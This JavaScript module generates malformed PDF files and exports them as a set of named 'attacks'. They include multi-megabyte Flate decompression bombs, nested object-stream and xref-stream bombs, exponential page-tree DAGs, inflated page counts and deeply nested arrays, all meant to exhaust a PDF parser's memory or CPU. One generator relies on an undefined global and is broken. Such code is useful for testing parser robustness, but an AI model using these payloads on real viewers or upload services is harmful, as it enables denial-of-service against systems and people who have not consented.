import { deflateSync, createDeflate, constants } from 'node:zlib'
// objs: Map num -> {dict, stream}
export function build(objs, { xrefStream } = {}) {
  const out=[]; let len=0; const places={}
  const w=(b)=>{b=typeof b==='string'?Buffer.from(b,'latin1'):b;out.push(b);len+=b.length}
  w('%PDF-1.7\n')
  for (const [n,o] of Object.entries(objs)) { places[n]=len
    if (typeof o==='string') w(`${n} 0 obj\n${o}\nendobj\n`)
    else { w(`${n} 0 obj\n<<${o.dict}/Length ${o.stream.length}>>\nstream\n`); w(o.stream); w('\nendstream\nendobj\n') } }
  const size=Math.max(...Object.keys(objs).map(Number))+1
  const start=len
  if (xrefStream) { const x=xrefStream(places,size,start); w(`${x.n} 0 obj\n<<${x.dict}/Length ${x.stream.length}>>\nstream\n`); w(x.stream); w('\nendstream\nendobj\n') }
  else { let t=`xref\n0 ${size}\n0000000000 65535 f \n`
    for(let i=1;i<size;i++) t+= places[i]!==undefined?`${String(places[i]).padStart(10,'0')} 00000 n \n`:'0000000000 65535 f \n'
    w(t+`trailer\n<</Size ${size}/Root 1 0 R>>\n`) }
  w(`startxref\n${start}\n%%EOF\n`)
  return Buffer.concat(out)
}
/** zeros of n MB, compressed */
export async function zeros(mb, prefix='', suffix='') { const d=createDeflate({level:9}); const parts=[]; d.on('data',c=>parts.push(c)); const done=new Promise(r=>d.on('end',r)); const z=Buffer.alloc(1<<20,32)
  if(prefix) d.write(Buffer.from(prefix)); for(let i=0;i<mb;i++) if(!d.write(z)) await new Promise(r=>d.once('drain',r)); if(suffix) d.write(Buffer.from(suffix)); d.end(); await done; return Buffer.concat(parts) }
const rows6=(p,size,start)=>{const rows=[[0,0,255],[1,p[1],0],[1,p[2],0],[2,5,0],[0,0,0],[1,p[5],0],[1,start,0]]
     const b=Buffer.alloc(rows.length*6); rows.forEach(([t,a,c],i)=>{b[i*6]=t;b.writeUInt32BE(a,i*6+1);b[i*6+5]=c})
     return {n:6,dict:'/Type/XRef/Size 7/W[1 4 1]/Root 1 0 R',stream:b}}
async function zeros1(unit,mb,prefix,suffix){const parts=[];const d=createDeflate({level:9});d.on('data',c=>parts.push(c));const done=new Promise(r=>d.on('end',r));const z=Buffer.alloc(1<<20,unit);d.write(Buffer.from(prefix));for(let i=0;i<mb;i++)if(!d.write(z))await new Promise(r=>d.once('drain',r));d.write(Buffer.from(suffix));d.end();await done;return Buffer.concat(parts)}
const page=(c,extra='')=>`<</Type/Page/Parent 2 0 R/MediaBox[0 0 100 100]${c?`/Contents ${c} 0 R`:''}${extra}>>`
const basic=(kids='3 0 R',count=1)=>({1:'<</Type/Catalog/Pages 2 0 R>>',2:`<</Type/Pages/Count ${count}/Kids[${kids}]>>`})
export const attacks={
  async contentsBomb(mb){return build({...basic(),3:page(4),4:{dict:'/Filter/FlateDecode',stream:await zeros(mb)}})},
  async doubleBomb(mb){const a=await zeros(mb);return build({...basic(),3:page(4),4:{dict:'/Filter[/FlateDecode/FlateDecode]',stream:deflateSync(a,{level:9})}})},
  async objStmBomb(mb){const s=await zeros(mb,'3 0       <</Type/Page/Parent 2 0 R/MediaBox[0 0 100 100]>>');return build({...basic(),5:{dict:'/Type/ObjStm/N 1/First 10/Filter/FlateDecode',stream:s}},{xrefStream:(p,size,start)=>{
     const rows=[[0,0,255],[1,p[1],0],[1,p[2],0],[2,5,0],[0,0,0],[1,p[5],0],[1,start,0]]
     const b=Buffer.alloc(rows.length*6); rows.forEach(([t,a,c],i)=>{b[i*6]=t;b.writeUInt32BE(a,i*6+1);b[i*6+5]=c})
     return {n:6,dict:'/Type/XRef/Size 7/W[1 4 1]/Root 1 0 R',stream:b}}})},
  async xrefBomb(mb){return build({...basic(),3:page()},{xrefStream:(p,size,start)=>({n:6,dict:`/Type/XRef/Size ${mb<<18}/W[1 2 1]/Root 1 0 R/Filter/FlateDecode`,stream:globalThis.z})})},
  async str(mb){return build({...basic(),3:page(0,`/X(${'a'.repeat(mb<<20)})`)})},
  async hex(mb){return build({...basic(),3:page(0,`/X<${'a'.repeat(mb<<20)}>`)})},
  async strZip(mb){const head='3 0       <</Type/Page/Parent 2 0 R/MediaBox[0 0 100 100]/X(';const s=await zeros(mb,head,')>>');return build({...basic(),5:{dict:'/Type/ObjStm/N 1/First 10/Filter/FlateDecode',stream:s}},{xrefStream:rows6})},
  async arrZip(mb){const s=await zeros1('1 ',mb,'3 0       <</Type/Page/Parent 2 0 R/MediaBox[0 0 100 100]/X[',']>>');return build({...basic(),5:{dict:'/Type/ObjStm/N 1/First 10/Filter/FlateDecode',stream:s}},{xrefStream:rows6})},
  async dictZip(mb){const s=await zeros1('<<>>',mb,'3 0       <</Type/Page/Parent 2 0 R/MediaBox[0 0 100 100]/X[',']>>');return build({...basic(),5:{dict:'/Type/ObjStm/N 1/First 10/Filter/FlateDecode',stream:s}},{xrefStream:rows6})},
  async nTable(n){return build({...basic(),5:{dict:`/Type/ObjStm/N ${n}/First 10`,stream:Buffer.from('3 0 4 5 6 7')}},{xrefStream:rows6})},
  async xrefMany(mb){const s=deflateSync(Buffer.alloc(mb<<20),{level:9});return build({...basic(),3:page()},{xrefStream:(p,size)=>({n:6,dict:`/Type/XRef/Size ${mb<<20}/W[0 0 1]/Root 1 0 R/Filter/FlateDecode`,stream:s})})},
  async count(n){return build({...basic('3 0 R',n),3:page()})},
  async dag(depth){const o={1:'<</Type/Catalog/Pages 2 0 R>>'};let n=2**depth;for(let i=0;i<depth;i++){o[i+2]=`<</Type/Pages/Count ${n}/Kids[${i+3} 0 R ${i+3} 0 R]>>`;n/=2}o[depth+2]=page();return build(o)},
  async deep(n){return build({...basic(),3:page(0,'/X '+'['.repeat(n)+']'.repeat(n))})},
  async bigStream(mb){const s=Buffer.alloc(mb<<20,'x');return build({...basic(),3:page(4),4:{dict:'/Filter/DCTDecode',stream:s}})},
  async shared(pages,mb){const o={1:'<</Type/Catalog/Pages 2 0 R>>'};const kids=[];for(let i=0;i<pages;i++){kids.push(`${i+5} 0 R`);o[i+5]=`<</Type/Page/Parent 2 0 R/MediaBox[0 0 100 100]/Resources 3 0 R>>`}
     o[2]=`<</Type/Pages/Count ${pages}/Kids[${kids.join(' ')}]>>`;o[3]='<</XObject<</I 4 0 R>>>>';o[4]={dict:'/Type/XObject/Subtype/Image/Width 1000/Height 1000/ColorSpace/DeviceGray/BitsPerComponent 8/Filter/DCTDecode',stream:Buffer.alloc(mb<<20,'x')};return build(o)},
  async manyObjects(n){let a='';for(let i=0;i<n;i++)a+='<</A 1>>';return build({...basic(),3:page(0,`/X[${a}]`)})},
}
